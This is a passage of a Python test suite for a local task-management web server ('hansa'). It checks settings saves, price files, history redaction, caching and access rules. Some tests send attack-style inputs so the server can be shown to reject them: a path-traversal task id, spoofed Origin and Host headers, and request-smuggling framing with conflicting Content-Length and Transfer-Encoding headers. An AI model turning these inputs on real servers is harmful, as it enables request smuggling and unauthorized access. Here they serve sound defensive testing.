        self.assertEqual(views.task_list(self.desk, page=100)["page"], 20)
        self.assertEqual(views.task_list(self.desk, page=-1)["page"], 1)
        print(f"All tasks: first page of 1,000 metadata records in {elapsed:.4f}s")

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_all_tasks_page_translates_filters_pages_plain_text_and_existing_details(self):
        rows = [{"id": f"t{number:04d}", "title": "<b>x</b>" if number == 1000 else f"Task {number}",
                 "lane": "x", "state": "replaced", "created": 1700000000, "finished": 1700000010,
                 "verdict": "holds"} for number in range(1000, 950, -1)]
        replies = {"/api/tasks": {"rows": rows, "page": 1, "pages": 2, "total": 51,
                                  "states": list(views.STATES), "lanes": ["x"]},
                   "/api/task?id=t1000": {"meta": {"id": "t1000", "created": 1700000000},
                                           "text": "Report: <b>plain</b>"},
                   "pagePreferences": {"session": {"hansa.token": "example-page-key"}}}
        harness = self.tmp / "all-tasks-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for language in ("en", "zh"):
            with self.subTest(language=language):
                result = subprocess.run(["node", str(harness), str(page), "all-tasks", language],
                                        input=json.dumps(replies), capture_output=True, text=True, timeout=60)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(json.loads(result.stdout), {"ok": True})

    def test_account_prices_get_separates_skipped_models(self):
        good = {"in": 0, "out": 2, "cache_read": 0.5}
        bad = {"a: b": {}, "bad\ud800": {"in": -1, "out": 1}}
        write_json(prices.prices_file(self.desk), {"version": 1, "prices": {"model": good, **bad}})
        code, reply, _ = self.web_request("/api/settings", headers={"Authorization": "Bearer " + self.desk.web_token()})
        self.assertEqual(code, 200)
        self.assertEqual(reply["account_prices"], {"model": good})
        self.assertEqual(reply["account_prices_problem"], "")
        self.assertEqual(set(reply["account_prices_skipped"]), set(bad))
        self.assertIn("in and out", reply["account_prices_skipped"]["a: b"])
        self.assertIn("finite", reply["account_prices_skipped"]["bad\ud800"])
        self.assertEqual(reply["problems"], [])

    def test_account_prices_untouched_without_changes(self):
        path = prices.prices_file(self.desk)
        for extra in ({}, {"account_price_changes": []}):
            loaded = public_settings(self.desk)
            self.assertEqual((loaded["account_prices"], loaded["account_prices_skipped"],
                              loaded["account_prices_problem"]), ({}, {}, ""))
            loaded["settings"]["cool_minutes"] += 1
            self.assertTrue(save_from_page(self.desk, {"settings": loaded["settings"], **extra})["ok"])
            self.assertFalse(path.exists())
            self.assertFalse(path.with_suffix(".lock").exists())

    def test_account_prices_and_desk_save_together(self):
        value = {"in": 0, "out": 2.5}
        body = {"settings": {**self.desk.settings(), "cool_minutes": 42}, "rev": self.desk.settings_rev(),
                "account_price_changes": [{"model": "m", "was": None, "now": value}]}
        code, reply, _ = self.settings_post("/api/settings", body, {})
        self.assertEqual((code, reply["ok"]), (200, True))
        self.assertEqual(prices.read(self.desk), ({"m": value}, "", []))
        self.assertEqual(self.desk.settings()["cool_minutes"], 42)
        self.assertNotIn("m", self.desk.settings()["prices"])

    def test_account_prices_wait_for_desk_validation(self):
        before = self.settings_and_keys()
        value = {"in": 1, "out": 3}
        for rev, minutes, why in (("stale", 2, "changed since"), (self.desk.settings_rev(), -1, "cool_minutes")):
            reply = save_from_page(self.desk, {"settings": {**self.desk.settings(), "cool_minutes": minutes},
                "rev": rev, "account_price_changes": [{"model": "m", "was": None, "now": value}]})
            self.assertFalse(reply["ok"])
            self.assertIn(why, reply["problems"][0])
            self.assertEqual(self.settings_and_keys(), before)
            self.assertFalse(prices.prices_file(self.desk).with_suffix(".lock").exists())
        reply = save_from_page(self.desk, {"settings": self.desk.settings(),
            "account_price_changes": [{"model": "m", "was": None, "now": value}]})
        self.assertTrue(reply["ok"])
        self.assertEqual(public_settings(self.desk)["account_prices"], {"m": value})

    def test_account_prices_stale_names_all_conflicts(self):
        path = prices.prices_file(self.desk)
        value = {"in": 1, "out": 3}
        write_json(path, {"version": 1, "prices": {"changed": value}})
        before = self.settings_and_keys(), path.read_bytes()
        changes = [{"model": "changed", "was": None, "now": value},
                   {"model": "removed", "was": value, "now": None}, {"model": "fresh", "was": None, "now": value}]
        reply = save_from_page(self.desk, {"settings": {**self.desk.settings(), "cool_minutes": 42},
                                           "account_price_changes": changes})
        self.assertFalse(reply["ok"])
        [problem] = reply["problems"]
        self.assertTrue(problem.startswith("the settings changed since this page loaded them"))
        self.assertIn("changed, removed", problem)
        self.assertNotIn("fresh", problem)
        self.assertEqual((self.settings_and_keys(), path.read_bytes()), before)

    def test_account_prices_invalid_like_desk_prices(self):
        before = self.settings_and_keys()
        bad = {"missing": {}, "negative": {"in": -1, "out": False}}
        settings = {**self.desk.settings(), "cool_minutes": 42}
        local = save_from_page(self.desk, {"settings": {**settings, "prices": bad}})
        self.assertEqual([p["code"] for p in local["problem_details"]], ["price_required", "price_number", "price_number"])
        changes = [{"model": m, "was": None, "now": p} for m, p in bad.items()]
        self.assertEqual(save_from_page(self.desk, {"settings": settings, "account_price_changes": changes}), local)
        for malformed in (None, {}, "", [None]):
            self.assertFalse(save_from_page(self.desk, {"settings": settings, "account_price_changes": malformed})["ok"])
        self.assertEqual(self.settings_and_keys(), before)
        self.assertFalse(prices.prices_file(self.desk).exists())

    def test_account_prices_file_problem_only_blocks_account_writes(self):
        path = prices.prices_file(self.desk)
        path.write_text("broken")
        loaded = public_settings(self.desk)
        self.assertIn("JSON", loaded["account_prices_problem"])
        self.assertEqual((loaded["account_prices"], loaded["account_prices_skipped"], loaded["problems"]), ({}, {}, []))
        loaded["settings"]["cool_minutes"] = 42
        self.assertTrue(save_from_page(self.desk, {"settings": loaded["settings"]})["ok"])
        self.assertEqual(self.desk.settings()["cool_minutes"], 42)
        self.assertEqual(path.read_text(), "broken")
        self.assertFalse(path.with_suffix(".lock").exists())
        before = self.settings_and_keys()
        for why in ("JSON", "disk full"):
            if why == "disk full":
                write_json(path, {"version": 1, "prices": {}})
            raw = path.read_bytes()
            with unittest.mock.patch.object(prices, "write_text", side_effect=OSError("disk full")):
                reply = save_from_page(self.desk, {"settings": {**loaded["settings"], "cool_minutes": 43},
                    "account_price_changes": [{"model": "m", "was": None, "now": {"in": 1, "out": 2}}]})
            self.assertFalse(reply["ok"])
            [problem] = reply["problems"]
            self.assertIn(why, problem)
            self.assertEqual(reply["problem_details"], [{"code": "account_prices", "values": {"why": problem}}])
            self.assertEqual((self.settings_and_keys(), path.read_bytes()), (before, raw))

    def test_account_prices_follow_settings_access_rules(self):
        before = self.settings_and_keys()
        body = {"settings": {**self.desk.settings(), "cool_minutes": 42},
                "account_price_changes": [{"model": "m", "was": None, "now": {"in": 1, "out": 2}}]}
        headers = {"Authorization": "Bearer " + self.desk.web_token(), "X-Hansa": "1"}
        for bind, host, why in (("127.0.0.1", "desk.example", "settings_local_only"),
                                ("0.0.0.0", "localhost", "page_read_only")):
            code, reply, _ = self.web_handler_request(self.web_handler(self.desk, bind), "/api/settings",
                method="POST", headers={**headers, "Host": host}, data=json.dumps(body).encode())
            self.assertEqual((code, reply["ok"], reply["code"]), (200, False, why))
            self.assertEqual(self.settings_and_keys(), before)
            self.assertFalse(prices.prices_file(self.desk).exists())
        self.assertTrue(self.page_save(lambda s: s.update(settings_from_outside=True))["ok"])
        self.assertTrue(self.settings_post("/api/settings", body, {"Host": "desk.example"})[1]["ok"])
        self.assertIn("m", prices.read(self.desk)[0])

    def test_account_prices_still_win_over_unsaved_defaults(self):
        settings = self.desk.settings()
        defaults = settings.pop("prices")
        write_json(self.desk.settings_path, settings)
        model = "claude-opus-5"
        write_json(prices.prices_file(self.desk), {"version": 1, "prices": {model: {"in": 7, "out": 9}}})
        self.hansa("concurrency", "2")
        self.assertNotIn("prices", self.desk._saved_settings())
        self.assertTrue(self.page_save(lambda s: s.update(cool_minutes=42))["ok"])
        self.assertNotIn("prices", self.desk._saved_settings())
        self.assertEqual(cost.price_for(model, cost.PriceTables(self.desk))["in"], 7)
        self.assertTrue(self.page_save(lambda s: s.update(prices={}))["ok"])
        self.assertEqual(self.desk._saved_settings()["prices"], {})
        self.assertTrue(self.page_save(lambda s: s.update(prices=defaults))["ok"])
        self.assertEqual(self.desk._saved_settings()["prices"], defaults)

    def test_settings_saved_from_a_stale_page_are_refused(self):
        first, second = public_settings(self.desk), public_settings(self.desk)  # two tabs, opened together
        first["settings"]["concurrency"] = 3
        self.assertEqual(self.desk.save_settings(first["settings"], rev=first["rev"]), [])
        second["settings"]["cool_minutes"] = 5
        problems = self.desk.save_settings(second["settings"], rev=second["rev"])
        self.assertTrue(problems and "changed since" in problems[0], problems)
        self.assertEqual((self.desk.settings()["concurrency"], self.desk.settings().get("cool_minutes", 30)), (3, 30))

    def test_a_stale_page_is_refused_before_any_other_check(self):
        target = (self.tmp / "target").resolve()
        target.mkdir()
        link = self.tmp.resolve() / "link"
        link.symlink_to(target)
        self.assertTrue(self.page_save(lambda s: s.update(workers_may_not_read=[str(link)]))["ok"])
        loaded = json.loads(json.dumps(public_settings(self.desk)))  # the principal's page, open
        link.unlink()
        link.symlink_to("/usr/lib")  # an entry gone bad, which a fresh page's save is refused for
        s = self.desk.settings()
        s["concurrency"] = 3  # and the settings changed since the page loaded them
        self.assertEqual(self.desk.save_settings(s), [])
        loaded["settings"]["workers_may_not_read"].append(str(self.tmp.resolve() / "keys"))
        told = save_from_page(self.desk, {"settings": loaded["settings"], "rev": loaded["rev"]})
        self.assertEqual(told, {"ok": False, "problems": [
            "the settings changed since this page loaded them (another tab or a command); press Reload, then make the "
            "change again"]})

    def test_the_page_only_shows_tasks_by_their_id(self):
        skip_unless_ports(self)
        (self.desk.root / "x").mkdir()
        (self.desk.root / "x" / "meta.json").write_text(json.dumps({"id": "x", "title": "not a task", "state": "done"}))
        httpd = start_web(self.desk, "127.0.0.1", 0)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"
        try:
            with self.assertRaises(urllib.error.HTTPError) as e:
                urllib.request.urlopen(urllib.request.Request(f"{base}/api/task?id=../x",
                                       headers={"Authorization": "Bearer " + self.desk.web_token()}))
            self.assertEqual(e.exception.code, 404)
        finally:
            httpd.shutdown()
            httpd.server_close()

    def test_a_page_bound_beyond_this_machine_counts_every_request_from_outside_and_changes_nothing(self):
        skip_unless_ports(self)
        from hansa import web
        self.assertFalse(web.loopback("0.0.0.0"))
        self.assertTrue(web.loopback("::1"))
        s = json.loads(self.desk.settings_path.read_text())
        s["settings_from_outside"] = True  # not even the principal's switch opens it
        self.desk.settings_path.write_text(json.dumps(s))
        self.assertIs(self.desk.settings().get("settings_from_outside"), True)
        # bound on loopback here (the test's sandbox), as if on a wider address
        with unittest.mock.patch.object(web, "loopback", return_value=False):
            httpd = start_web(self.desk, "127.0.0.1", 0)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"
        auth = {"Authorization": "Bearer " + self.desk.web_token(), "Host": "127.0.0.1"}
        try:
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/settings", headers=auth)) as r:
                self.assertTrue(json.load(r)["from_outside"])  # whatever its Host says
            for path in ("/api/pause", "/api/settings"):
                with urllib.request.urlopen(urllib.request.Request(
                        f"{base}{path}", data=b"{}", method="POST", headers={**auth, "X-Hansa": "1",
                                                                            "Content-Type": "application/json"})) as r:
                    said = json.load(r)
                self.assertEqual((said["ok"], said["code"]), (False, "page_read_only"))
                self.assertIn("only shows", said["problems"][0])
            self.assertFalse(self.desk.paused())
        finally:
            httpd.shutdown()
            httpd.server_close()

    def test_merge_wait_page_test_reports_a_skip_without_node(self):
        # Without node the page assertion must be a visible skip, before starting a server or task.
        with unittest.mock.patch("shutil.which", return_value=None):
            with self.assertRaisesRegex(unittest.SkipTest, "needs node"):
                self.test_the_page_shows_merge_checks_with_what_they_wait_for()

    def test_the_page_shows_merge_checks_with_what_they_wait_for(self):
        if not shutil.which("node"):
            self.skipTest("needs node to run the page's script")
        skip_unless_ports(self)
        d, t1, t2 = self.two_lanes(check="test -f README.md")
        t3 = self.desk.new_task("Add b.txt again", lane="b")
        self.settle(d, t3)
        s = self.desk.settings()
        s["lanes"]["b"]["check"] = "sleep 30"
        self.assertEqual(self.desk.save_settings(s), [])
        self.hansa("merge", t1)
        self.hansa("merge", t2)
        self.hansa("merge", t3)
        end = time.time() + 20
        while (self.desk.meta(t2).get("merge_check") or {}).get("phase") != "running" and time.time() < end:
            d.tick()
            time.sleep(0.1)
        self.addCleanup(lambda: (self.hansa("cancel", t2), d.tick()))
        httpd = start_web(self.desk, "127.0.0.1", 0)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"
        tok = self.desk.web_token()
        try:
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/status",
                                        headers={"Authorization": "Bearer " + tok})) as r:
                status = json.load(r)
                merging = {m["id"]: m for m in status["merging"]}
            with urllib.request.urlopen(f"{base}/?t={tok}") as r:
                page = r.read().decode()
        finally:
            httpd.shutdown()
            httpd.server_close()
        self.assertEqual(status["review"], [])
        self.assertEqual((merging[t2]["phase"], merging[t2]["minutes"], merging[t2]["lane"]), ("running", 0, "b"))
        # t3 waits for t2's merge check on the same repository and base, which also keeps lane b busy
        self.assertEqual((merging[t3]["phase"], merging[t3]["busy_with"], merging[t3]["waits_for"]),
                         ("queued", t2, {"id": t2, "lane": "b"}))
        self.assertEqual(merging[t3]["where"], f"merge check queued: waits for {t2}'s merge check on lane b")  # as hansa status says
        # The merge section explains the running check and the queued check's wait. The review list is empty.
        harness, served = self.tmp / "merge-status-page.js", self.tmp / "served-merge-page.html"
        harness.write_text(self.PAGE_HARNESS)
        served.write_text(page)
        for language, merge_heading, review_heading, running, ahead, busy in (
                ("en", "Merging (checked together", "Waiting for review", "merge check running for 0 min",
                 f"merge check queued: waits for {t2}'s merge check on lane b",
                 f"merge check queued: waits for lane b, busy with {t2}"),
                ("zh", "正在合并检查", "做完待审", "合并检查已跑了 0 分钟",
                 f"合并检查在排队：等工作线 b 上 {t2} 的合并检查",
                 f"合并检查在排队：等工作线 b 空出来（现在在做 {t2}）")):
            for waiting_for_check, expected in ((True, ahead), (False, busy)):
                with self.subTest(language=language, waiting_for_check=waiting_for_check):
                    reply = json.loads(json.dumps(status))
                    if not waiting_for_check:
                        next(m for m in reply["merging"] if m["id"] == t3)["waits_for"] = None
                    rendered = subprocess.run(["node", str(harness), str(served), "status", language],
                                              input=json.dumps({"/api/status": reply, "/api/events": []}),
                                              capture_output=True, text=True, timeout=60)
                    self.assertEqual(rendered.returncode, 0, rendered.stderr)
                    text = json.loads(rendered.stdout)
                    for expected_text in (merge_heading, running, expected):
                        self.assertIn(expected_text, text)
                    self.assertNotIn(review_heading, text)

    def test_the_page_shows_how_long_the_check_itself_has_run(self):
        if not shutil.which("node"):
            self.skipTest("needs node to run the page script")
        skip_unless_ports(self)
        tid = self.desk.new_task("Add hello.txt")
        self.desk.update(tid, state="running", lane="a", phase="checking", started=time.time() - 8 * 60 - 5,
                         check_started=time.time() - 60 - 5)
        httpd = start_web(self.desk, "127.0.0.1", 0)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"
        tok = self.desk.web_token()
        try:
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/status",
                                        headers={"Authorization": "Bearer " + tok})) as r:
                running = {m["id"]: m for m in json.load(r)["running"]}
            with urllib.request.urlopen(f"{base}/?t={tok}") as r:
                page = r.read().decode()
        finally:
            httpd.shutdown()
            httpd.server_close()
        self.assertEqual((running[tid]["checking"], running[tid]["check_minutes"], running[tid]["minutes"]), (True, 1, 8))
        status = views.status(self.desk)
        status["server_up"] = True
        for language, [rendered] in self.picture_pages(status):
            row = rendered["rows"][0]
            self.assertEqual((row["step"], row["bars"][0]["value"]), ("check", "8"))
            self.assertIn("1 min so far (8 min in all)" if language == "en" else "检查已跑 1 分钟（一共 8 分钟）", row["text"])

    def test_web_gzip_negotiation_and_lengths(self):
        import gzip
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        for path in ("/", "/api/status", "/api/events", "/api/settings", "/missing"):
            _, plain, _ = self.web_request(path, headers=auth, raw=True)
            for accept in ("gzip", "br, GZip; q=0.5", "*;q=1"):
                with self.subTest(path=path, accept=accept):
                    _, body, headers = self.web_request(path, headers={**auth, "Accept-Encoding": accept}, raw=True)
                    self.assertEqual(headers.get("Content-Encoding"), "gzip")
                    self.assertEqual(int(headers["Content-Length"]), len(body))
                    self.assertEqual(gzip.decompress(body), plain)
                    self.assertIn("Accept-Encoding", headers["Vary"])
            for accept in ("", "br", "gzip;q=0", "gzip;q=0, *;q=1", "gzip;q=invalid"):
                with self.subTest(path=path, accept=accept):
                    _, body, headers = self.web_request(path, headers={**auth, "Accept-Encoding": accept}, raw=True)
                    self.assertNotIn("Content-Encoding", headers)
                    self.assertEqual(int(headers["Content-Length"]), len(body))
                    self.assertEqual(body, plain)

    def test_web_history_matches_command_order_filters_and_limit(self):
        from hansa import history
        self.hansa("lane", "set", "a", "check", "echo first")
        self.hansa("concurrency", "2")
        self.hansa("lane", "set", "a", "check", "echo latest")
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        before = (self.desk.state_dir / "settings-history.jsonl").read_bytes()
        for kind, name in (("", ""), ("lane", "a"), ("provider", "claude")):
            with self.subTest(kind=kind):
                query = urllib.parse.urlencode({"kind": kind, "name": name, "last": 2})
                code, data, _ = self.web_request("/api/history?" + query, headers=auth)
                self.assertEqual(code, 200)
                self.assertEqual(data, history.read(self.desk, kind, name, 2))
                args = (kind, name) if kind else ()
                lines = self.hansa("explain", "history", *args, "--last", "2").splitlines()[1:]
                changes = history.changes(history.read(self.desk, kind, name)["entries"])[:2]  # --last counts changes
                self.assertEqual([line[2:] for line in lines if line.startswith("  ")],
                                 [e["path"] + ": " + e["change"] for fields in changes for e in reversed(fields)])
                self.assertEqual(len([line for line in lines if not line.startswith("  ")]), len(changes))
                expected = [e for e in reversed(self.history_entries()) if not kind or
                            e["path"].startswith(("lanes" if kind == "lane" else "providers") + "." + name + ".")][:2]
                self.assertEqual([{k: v for k, v in e.items() if k != "change"} for e in data["entries"]], expected)
        self.assertEqual((self.desk.state_dir / "settings-history.jsonl").read_bytes(), before)

    def test_web_history_withholds_recorded_and_newly_known_keys(self):
        recorded, later = "example-recorded-credential", "example-later-credential"
        self.hansa("lane", "brief", "a", "text " + later)
        self.desk.write_key("claude", later, by="page")
        self.desk.write_key("claude", recorded, by="page")
        self.desk.key_file("other").write_text(later + "\n")
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        code, data, _ = self.web_request("/api/history", headers=auth)
        self.assertEqual(code, 200)
        raw = json.dumps(data)
        for key in (recorded, later):
            self.assertNotIn(key, raw)
        for e in data["entries"][:3]:
            self.assertTrue(e["redacted"])
            self.assertEqual(e["change"], "set (values withheld)" if e["path"].endswith(".key") else "changed (values withheld)")
            self.assertNotIn("old", e)
            self.assertNotIn("new", e)

    def test_web_history_does_not_create_a_missing_history(self):
        path = self.desk.state_dir / "settings-history.jsonl"
        path.unlink()
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        code, data, headers = self.web_request("/api/history", headers=auth)
        self.assertEqual((code, data), (200, {"recording_since": None, "entries": []}))
        self.assertEqual(self.web_request("/api/history", headers={**auth, "If-None-Match": headers["ETag"]})[0], 304)
        self.assertFalse(path.exists())

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_web_history_page_lazy_filters_more_and_minute_poll(self):
        from hansa import web
        replies = {"/api/settings": public_settings(self.desk), "/api/status": views.status(self.desk),
                   "/api/events": [], "pagePreferences": {"session": {"hansa.token": "example-page-key"}}}
        harness = self.tmp / "history-page.js"
        harness.write_text(self.PAGE_HARNESS)
        for language in ("en", "zh"):
            r = subprocess.run(["node", str(harness), str(web.UI), "history", language],
                               input=json.dumps(replies), capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(json.loads(r.stdout), {"ok": True})

    def test_web_page_etag_revalidates_public_shell_and_changes_with_file(self):
        from hansa import web
        token = self.desk.web_token()
        code, body, headers = self.web_request("/?t=" + token, raw=True)
        self.assertEqual(code, 200)
        self.assertNotIn(token.encode(), body)
        self.assertEqual(headers["Cache-Control"], "private, no-cache")
        for encoding in ("", "gzip"):
            code, body, checked = self.web_request("/", headers={"If-None-Match": headers["ETag"],
                                                               "Accept-Encoding": encoding}, raw=True)
            self.assertEqual((code, body), (304, b""))
            self.assertEqual(checked["ETag"], headers["ETag"])
            # A 304 has no body and must not claim its zero-byte body is the representation's length.
            self.assertNotIn("Content-Length", checked)
        with unittest.mock.patch.object(web, "UI", unittest.mock.Mock(read_bytes=lambda: b"changed public shell")):
            code, body, changed = self.web_request("/", headers={"If-None-Match": headers["ETag"]}, raw=True)
        self.assertEqual((code, body), (200, b"changed public shell"))
        self.assertNotEqual(changed["ETag"], headers["ETag"])

    def test_web_poll_etags_change_with_data_and_never_bypass_auth(self):
        from hansa import web
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        status = views.status(self.desk)
        events = [{"event": "task_added", "task": "t0001"}]
        for path, target, reply in (("/api/status", "views.status", status),
                                     ("/api/events", "_events", events)):
            with unittest.mock.patch("hansa.web." + target, return_value=reply):
                code, body, headers = self.web_request(path, headers=auth)
                self.assertEqual((code, body), (200, reply))
                self.assertEqual(headers["Cache-Control"], "no-store")
                tag = headers["ETag"]
                for condition in (tag, tag.removeprefix("W/"), '"other", ' + tag, "*"):
                    code, body, checked = self.web_request(path, headers={**auth, "If-None-Match": condition}, raw=True)
                    self.assertEqual((code, body), (304, b""))
                    self.assertEqual(checked["Cache-Control"], "no-store")
                for credentials in ({}, {"Authorization": "Bearer wrong"}):
                    self.assertEqual(self.web_request(path, headers={**credentials, "If-None-Match": tag})[0], 403)
            changed = {**status, "paused": "changed"} if path.endswith("status") else events + [{"event": "paused"}]
            with unittest.mock.patch("hansa.web." + target, return_value=changed):
                code, body, headers = self.web_request(path, headers={**auth, "If-None-Match": tag})
                self.assertEqual((code, body), (200, changed))
                self.assertNotEqual(headers["ETag"], tag)

    def test_the_outside_page_shows_helpers_effort_and_cannot_save_it(self):
        self.assertEqual(self.page_save(lambda s: s.update(helpers_effort="high")), self.saved())
        headers = {"Host": "desk.example"}
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        code, reply, _ = self.web_request("/api/settings", headers={**auth, **headers})
        self.assertEqual((code, reply["from_outside"], reply["settings"]["helpers_effort"]), (200, True, "high"))
        before = self.settings_and_keys()
        body = {"settings": {**reply["settings"], "helpers_effort": "max"}, "rev": reply["rev"]}
        self.assert_settings_refused_from_outside(*self.settings_post("/api/settings", body, headers)[:2])
        self.assertEqual(self.settings_and_keys(), before)

    def test_browser_headers_keep_a_request_with_rewritten_host_outside(self):
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        settings = {"settings": {**self.desk.settings(), "cool_minutes": 31}}
        for headers in ({"Origin": "https://desk.example", "Sec-Fetch-Site": "same-origin"},
                        {"origin": "https://localhost.desk.example"},
                        {"Origin": "https://localhost@desk.example"},
                        {"Origin": "null"}, {"Origin": "http://[::1]desk.example"},
                        {"sec-fetch-site": "cross-site"},
                        {"Origin": "http://localhost:8765", "Sec-Fetch-Site": "cross-site"}):
            with self.subTest(headers=headers):
                before = self.settings_and_keys()
                code, reply, _ = self.web_request("/api/settings", headers={**auth, **headers})
                self.assertEqual(code, 200)
                self.assertIs(reply["from_outside"], True)
                self.assert_settings_refused_from_outside(*self.settings_post("/api/settings", settings, headers)[:2])
                self.assertEqual(self.settings_and_keys(), before)

    def test_local_browser_headers_leave_settings_writable(self):
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        for i, headers in enumerate((
            {"Sec-Fetch-Site": "none"}, {"Sec-Fetch-Site": "same-origin"},
            {"Origin": "http://localhost:8765"},
            {"Origin": "http://LoCaLhOsT:8765", "Sec-Fetch-Site": "same-origin"},
            {"Host": "[::1]:8765", "Origin": "http://[::1]:8765", "Sec-Fetch-Site": "same-origin"},
            {"Origin": "http://127.0.0.2:8765", "Sec-Fetch-Site": "none"},
        )):
            with self.subTest(headers=headers):
                code, reply, _ = self.web_request("/api/settings", headers={**auth, **headers})
                self.assertEqual(code, 200)
                self.assertIs(reply["from_outside"], False)
                settings = {"settings": {**self.desk.settings(), "cool_minutes": 40 + i}}
                code, reply, _ = self.settings_post("/api/settings", settings, headers)
                self.assertEqual((code, reply["ok"]), (200, True), reply)
                self.assertEqual(self.desk.settings()["cool_minutes"], 40 + i)

    def test_settings_switch_is_validated_and_only_the_page_saves_it(self):
        s = self.desk.settings()
        for value in ("yes", 1, None, []):
            with self.subTest(value=value):
                before = self.settings_and_keys()
                _, body, _ = self.settings_post("/api/settings", {"settings": {**s, "settings_from_outside": value}}, {})
                self.assertFalse(body["ok"])
                self.assertIn("settings_from_outside must be true or false", body["problems"])
                self.assertEqual(self.settings_and_keys(), before)
        self.assertTrue(self.desk.save_settings({**s, "settings_from_outside": True}, by="coordinator"))
        self.assertIs(self.desk.settings()["settings_from_outside"], False)
        # an older page that leaves the field out keeps it
        self.assertTrue(save_from_page(self.desk, {"settings": {**s, "settings_from_outside": True}})["ok"])
        older = {k: v for k, v in self.desk.settings().items() if k != "settings_from_outside"}
        self.assertTrue(save_from_page(self.desk, {"settings": {**older, "cool_minutes": 33}})["ok"])
        self.assertIs(self.desk.settings()["settings_from_outside"], True)

    def test_web_http11_reuses_connection_and_frames_responses_without_ports(self):
        from hansa import web
        import http.client
        with unittest.mock.patch.object(web.http.server, "ThreadingHTTPServer") as server, \
                unittest.mock.patch.object(web.threading, "Thread"):
            start_web(self.desk, "127.0.0.1", 0)
        handler = server.call_args.args[1]
        token = self.desk.web_token()

        class Buffer(io.BytesIO):
            def close(self):
                pass

        class Wire:
            def __init__(self, requests):
                self.input, self.output = Buffer(requests), Buffer()

            def makefile(self, *args):
                return self.input

            def sendall(self, data):
                self.output.write(data)

        def exchange(requests):
            wire = Wire(requests)
            handler(wire, ("127.0.0.1", 12345), server.return_value)
            return Wire(wire.output.getvalue())

        request = f"GET /api/events HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {token}\r\n\r\n".encode()
        zero_length = request.replace(b"\r\n\r\n", b"\r\nContent-Length: 0\r\nContent-Length: 00 \t\r\n\r\n")
        wire = exchange(zero_length + request)
        for _ in range(2):
            response = http.client.HTTPResponse(wire)
            response.begin()
            self.assertEqual((response.version, response.status), (11, 200))
            self.assertFalse(response.will_close)
            body = response.read()
            self.assertEqual(len(body), int(response.getheader("Content-Length")))
            self.assertIsInstance(json.loads(body), list)
        # A bodyless 304 must also leave the following response at the correct byte.
        tag = response.getheader("ETag")
        checked = request.replace(b"\r\n\r\n", ("\r\nIf-None-Match: " + tag + "\r\n\r\n").encode())
        wire = exchange(checked + request)
        for code in (304, 200):
            response = http.client.HTTPResponse(wire)
            response.begin()
            self.assertEqual(response.status, code)
            self.assertEqual(bool(response.read()), code == 200)
        post = (f"POST /api/pause HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {token}\r\n"
                "X-Hansa: 1\r\nContent-Length: 2\r\nContent-Length: 02\r\nExpect: 100-continue\r\n\r\n{}").encode()
        wire = exchange(post + request)
        self.assertEqual(wire.input.read(len(b"HTTP/1.1 100 Continue\r\n\r\n")), b"HTTP/1.1 100 Continue\r\n\r\n")
        for _ in range(2):
            response = http.client.HTTPResponse(wire)
            response.begin()
            self.assertEqual(response.status, 200)
            response.read()
        self.assertTrue(self.desk.paused())
        # Refusing a POST before reading its body must close, rather than interpret that body as a request.
        cases = [("", 403)] + [(f"Authorization: Bearer {token}\r\nX-Hansa: 1\r\n" + framing, 400)
                              for framing in ("Content-Length: -1\r\n", "Content-Length: invalid\r\n",
                                              f"Content-Length: {1 << 64}\r\n",
                                              "Transfer-Encoding: chunked\r\n")]
        for extra, code in cases:
            wire = exchange(("POST /api/pause HTTP/1.1\r\nHost: localhost\r\n" + extra + "\r\n{}").encode() + request)
            response = http.client.HTTPResponse(wire)
            response.begin()
            self.assertEqual(response.status, code)
            self.assertEqual(response.getheader("Connection"), "close")
            response.read()
            self.assertEqual(wire.input.read(), b"")

    def test_web_closes_get_and_head_with_a_body(self):
        skip_unless_ports(self)
        httpd = start_web(self.desk, "127.0.0.1", 0)
        self.addCleanup(httpd.server_close)
        self.addCleanup(httpd.shutdown)
        following = b"GET /missing HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
        for method in ("GET", "HEAD"):
            for framing, body in ((f"Content-Length: {len(following)}\r\n", following),
                                  ("Transfer-Encoding: chunked\r\n", b"%x\r\n%s\r\n0\r\n\r\n" % (len(following), following)),
                                  ("Transfer-Encoding:\r\n", following),
                                  (f"Content-Length: {len(following)}\r\nExpect: 100-continue\r\n", following)):
                with self.subTest(method=method, framing=framing):
                    self.assert_web_closes_with_one_response(httpd, method, framing, body, 400,
                                                             problem="request body is not allowed")

    def test_web_closes_ambiguous_framing_before_dispatch(self):
        skip_unless_ports(self)
        httpd = start_web(self.desk, "127.0.0.1", 0)
        self.addCleanup(httpd.server_close)
        self.addCleanup(httpd.shutdown)
        following = b"GET /missing HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
        for method in ("GET", "HEAD", "POST", "OPTIONS", "PUT"):
            for framing in ("Content-Length: 0\r\nTransfer-Encoding: chunked\r\n",
                            "Content-Length: 0\r\nTransfer-Encoding:\r\n",
                            "Content-Length: +0\r\n", "Content-Length: 0, 0\r\n",
                            "Content-Length:\r\n", "Content-Length: 0\r\nContent-Length: 1\r\n",
                            "Content-Length : 0\r\n", "Content-Length: +0\r\nExpect: 100-continue\r\n"):
                with self.subTest(method=method, framing=framing):
                    self.assert_web_closes_with_one_response(httpd, method, framing, following, 400,
